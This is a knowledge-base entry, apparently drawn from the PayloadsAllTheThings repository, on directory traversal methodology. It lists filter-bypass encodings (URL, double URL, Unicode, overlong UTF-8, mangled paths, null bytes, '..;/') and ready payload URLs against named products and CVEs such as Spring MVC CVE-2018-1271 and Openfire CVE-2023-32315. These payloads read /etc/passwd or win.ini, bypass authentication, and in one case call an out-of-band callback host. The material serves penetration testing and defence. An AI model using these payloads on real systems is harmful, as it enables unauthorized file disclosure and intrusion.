---
id: patt-directory-traversal-methodology
name: Directory Traversal — Methodology
description: We can use the `..` characters to access the parent directory, the following strings are several encoding that can help you bypass a poorly implemented filter.
tags: [web, payloadsallthethings, path-traversal, directory-traversal, dotdot, traversal]
stage: search
domain: [web]
phase: expert
source: payloadsallthethings:Directory Traversal/README.md
---

## Methodology

We can use the `..` characters to access the parent directory, the following strings are several encoding that can help you bypass a poorly implemented filter.

```powershell
../
..\
..\/
%2e%2e%2f
%252e%252e%252f
%c0%ae%c0%ae%c0%af
%uff0e%uff0e%u2215
%uff0e%uff0e%u2216
```

### URL Encoding

| Character | Encoded |
| --------- | ------- |
| `.`       | `%2e`   |
| `/`       | `%2f`   |
| `\`       | `%5c`   |

**Example:** IPConfigure Orchid Core VMS 2.0.5 - Local File Inclusion

```ps1
{{BaseURL}}/%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e/etc/passwd
```

### Double URL Encoding

Double URL encoding is the process of applying URL encoding twice to a string. In URL encoding, special characters are replaced with a % followed by their hexadecimal ASCII value. Double encoding repeats this process on the already encoded string.

| Character | Encoded |
| --------- | ------- |
| `.`       | `%252e` |
| `/`       | `%252f` |
| `\`       | `%255c` |

**Example:** Spring MVC Directory Traversal Vulnerability (CVE-2018-1271)

```ps1
{{BaseURL}}/static/%255c%255c..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/windows/win.ini
{{BaseURL}}/spring-mvc-showcase/resources/%255c%255c..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/windows/win.ini
```

### Unicode Encoding

| Character | Encoded  |
| --------- | -------- |
| `.`       | `%u002e` |
| `/`       | `%u2215` |
| `\`       | `%u2216` |

**Example**: Openfire Administration Console - Authentication Bypass (CVE-2023-32315)

```js
{{BaseURL}}/setup/setup-s/%u002e%u002e/%u002e%u002e/log.jsp
```

### Overlong UTF-8 Unicode Encoding

The UTF-8 standard mandates that each codepoint is encoded using the minimum number of bytes necessary to represent its significant bits. Any encoding that uses more bytes than required is referred to as "overlong" and is considered invalid under the UTF-8 specification. This rule ensures a one-to-one mapping between codepoints and their valid encodings, guaranteeing that each codepoint has a single, unique representation.

| Character | Encoded                         |
| --------- | ------------------------------- |
| `.`       | `%c0%2e`, `%e0%40%ae`, `%c0%ae` |
| `/`       | `%c0%af`, `%e0%80%af`, `%c0%2f` |
| `\`       | `%c0%5c`, `%c0%80%5c`           |

### Mangled Path

Sometimes you encounter a WAF which remove the `../` characters from the strings, just duplicate them.

```powershell
..././
...\.\
```

**Example:**: Mirasys DVMS Workstation <=5.12.6

```ps1
{{BaseURL}}/.../.../.../.../.../.../.../.../.../windows/win.ini
```

### NULL Bytes

A null byte (`%00`), also known as a null character, is a special control character (0x00) in many programming languages and systems. It is often used as a string terminator in languages like C and C++. In directory traversal attacks, null bytes are used to manipulate or bypass server-side input validation mechanisms.

**Example:** Homematic CCU3 CVE-2019-9726

```js
{{BaseURL}}/.%00./.%00./etc/passwd
```

**Example:** Kyocera Printer d-COPIA253MF CVE-2020-23575

```js
{{BaseURL}}/wlmeng/../../../../../../../../../../../etc/passwd%00index.htm
```

### Reverse Proxy URL Implementation

Nginx treats `/..;/` as a directory while Tomcat treats it as it would treat `/../` which allows us to access arbitrary servlets.

```powershell
..;/
```

**Example**: Pascom Cloud Phone System CVE-2021-45967

A configuration error between NGINX and a backend Tomcat server leads to a path traversal in the Tomcat server, exposing unintended endpoints.

```js
{{BaseURL}}/services/pluginscript/..;/..;/..;/getFavicon?host={{interactsh-url}}
```
